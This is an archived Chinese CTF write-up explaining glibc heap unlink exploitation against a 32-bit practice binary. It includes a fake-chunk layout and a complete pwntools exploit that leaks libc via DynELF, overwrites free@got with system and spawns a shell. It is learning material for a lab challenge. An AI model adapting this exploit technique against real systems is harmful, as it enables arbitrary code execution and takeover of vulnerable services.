---
title: heap vuln -- unlink
author: muhe
blog_name: o0xmuhe's blog
blog_url: https://o0xmuhe.github.io/
source_url: https://o0xmuhe.github.io/2016/02/15/heap-vuln-unlink
published_at: '2016-02-15'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- ctf
summary: 0x00:起因一直在堆的漏洞利用中不得要领，之前ZCTF又是三个堆的利用，血崩，chxx表哥给写了一个heap的pwn，学习学习。
license: 版权归原作者所有
content_hash: sha256:46208dbd3d42a42ac50905e3b0314ec33eb88c55086b938928d9aa813ab86619
---

> **原文标题**：heap vuln -- unlink
> **作者 / 博客**：muhe（[o0xmuhe's blog](https://o0xmuhe.github.io/)）
> **原文链接**：<https://o0xmuhe.github.io/2016/02/15/heap-vuln-unlink>
> **发布日期**：2016-02-15 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

#### 0x00:起因

一直在堆的漏洞利用中不得要领，之前ZCTF又是三个堆的利用，血崩，chxx表哥给写了一个heap的pwn，学习学习。

#### 0x01:

关于heap的unlink的漏洞利用，出的很早，在低版本的libc中，因为没有校验，导致在unlink的时候可以通过构造堆块dwordshoot，从而任意代码执行。
对于这种漏洞的学习，首先要了解malloc的工作原理及几种堆块的分配、使用方式。推荐文章 [Understanding glibc malloc](https://sploitfun.wordpress.com/2015/02/10/understanding-glibc-malloc/comment-page-1/)

#### 0x02:文件信息

![](https://my-own-image.oss-cn-beijing.aliyuncs.com/img/heap_unlink/o_info.png)

![](https://my-own-image.oss-cn-beijing.aliyuncs.com/img/heap_unlink/t_sec_check.png)

#### 0x03:分析

程序是一个菜单式的程序，可以用户自定义分配块的长度和内容，漏洞在于：edit的时候，没做长度校验导致可以溢出，通过构造可以bypass 在libc中unlink的校验，从而getshell。

![](https://my-own-image.oss-cn-beijing.aliyuncs.com/img/heap_unlink/o_vuln.png)

#### 0x04:在drops看到的姿势

[堆溢出的unlink利用方法](http://drops.wooyun.org/tips/7326)
按照文中给出的方式，为了bypass

```c
if (__builtin_expect (FD->bk != P || BK->fd != P, 0))
4malloc_printerr (check_action, "corrupted double-linked list", P);
```

这么一个指针的校验，我们找到一个特殊的 指针ptr是指向p的(p指向堆)
那么可以根据p去构造bk和fd两个指针

```
chunk0                malloc返回的ptr           chunk1        malloc返回的ptr
|                     |                        |             |
+-----------+---------+----+----+----+----+----+------+------+----+----+------+
|           |         |fake|fake|fake|fake| D  | fake | fake |    |    |      |
|           |         |prev|size| FD | BK | A  | prev | size&|    |    |      |
| prev_size |size&Flag|size|    |    |    | T  | size | flag |    |    |      |
|           |         |    |    |    |    | A  |      |      |    |    |      |
|           |         |    |    |    |    |    |      |      |    |    |      |
+-----------+---------+----+----+----+----+----+------+------+----+----+------+
                      |--------new_size--------|
                      list
```

```python
l32(0)  +  l32(0x89)  +  l32(list-0xc) + l32(list-0x8) +"A"*(128-4*4)
#fake_pre_szie + fake_size + fake_FD + fake_BK + DATA
#   4bytes        4bytes     4bytes    4bytes    128-4*4
#pre_size   +   size&flag
l32(0x80) + l32(0x88)
free(chunk_1)
```

分配两个长度合适的块，伪造第一个块，然后通过修改了第二个块的pre_size 和size
然后free(chunk1) 触发unlink

之后再次修改指针p 从而达到leak地址，修改地址的目的

#### 0x05:exp

```python
from pwn import *
context.update(os='linux', arch='i386')
p = remote('127.0.0.1',10001)
chunk_list = 0x8049d60
free_got = 0x8049ce8
flag = 0
def leak(addr):
    data = "A" * 0xc + p32(chunk_list-0xc) + p32(addr)
    global flag
    if flag == 0:
        set_chunk(0, data)
        flag = 1
    else:
        set_chunk2(0, data)
    res = ""
    p.recvuntil('5.Exit\n')
    res = print_chunk(1)
    print("leaking: %#x ---> %s" % (addr, res[0:4].encode('hex')))
    return res[0:4]
def add_chunk(len):
4print p.recvuntil('\n')
4p.sendline('1')
4print p.recvuntil('Input the size of chunk you want to add:')
4p.sendline(str(len))
def set_chunk(index,data):
4p.recvuntil('5.Exit\n')
4p.sendline('2')
4p.recvuntil('Set chunk index:')
4p.sendline(str(index))
4p.recvuntil('Set chunk data:')
4p.sendline(data)
def set_chunk2(index, data):
    p.sendline('2')
    p.recvuntil('Set chunk index:')
    p.sendline(str(index))
    p.recvuntil('Set chunk data:')
    p.sendline(data)
def del_chunk(index):
4p.recvuntil('\n')
4p.sendline('3')
4p.recvuntil('Delete chunk index:')
4p.sendline(str(index))
def print_chunk(index):
4p.sendline('4')
4p.recvuntil('Print chunk index:')
4p.sendline(str(index))
4res = p.recvuntil('5.Exit\n')
4return res
raw_input('add_chunk')
add_chunk(128)  #0
add_chunk(128)	#1
add_chunk(128)	#2
add_chunk(128)	#3
set_chunk(3, '/bin/sh')
#fake_chunk
payload = ""
payload += p32(0) + p32(0x89) + p32(chunk_list-0xc) + p32(chunk_list-0x8)
payload += "A"*(0x80-4*4)
#2nd chunk
payload += p32(0x80) + p32(0x88)
set_chunk(0,payload)
#get the pointer
del_chunk(1)
set_chunk(0, 'A' * 12 + p32(0x8049d54) + p32(0x8049d14))
raw_input('leak')
#leak system_addr
pwn_elf = ELF('./heap')
d = DynELF(leak, elf=pwn_elf)
sys_addr = d.lookup('system', 'libc')
print("system addr: %#x" % sys_addr)
raw_input('edit free@got')
data = "A" * 12 + p32(chunk_list-0xc) + p32(free_got)
set_chunk2('0', data)
set_chunk2('1', p32(sys_addr))
del_chunk('3')
p.interactive()
p.close()
```

![](https://my-own-image.oss-cn-beijing.aliyuncs.com/img/heap_unlink/o_getshell.png)

#### 0x06:参考

1. [Understanding glibc malloc](https://sploitfun.wordpress.com/2015/02/10/understanding-glibc-malloc/comment-page-1/)
2. [堆溢出的unlink利用方法](http://drops.wooyun.org/tips/7326)

- 最后还要感谢chxx大表哥的pwn和指导=。=
- 所有文件都在这里了 [文件下载](https://github.com/o0xmuhe/heap_pwn_study)
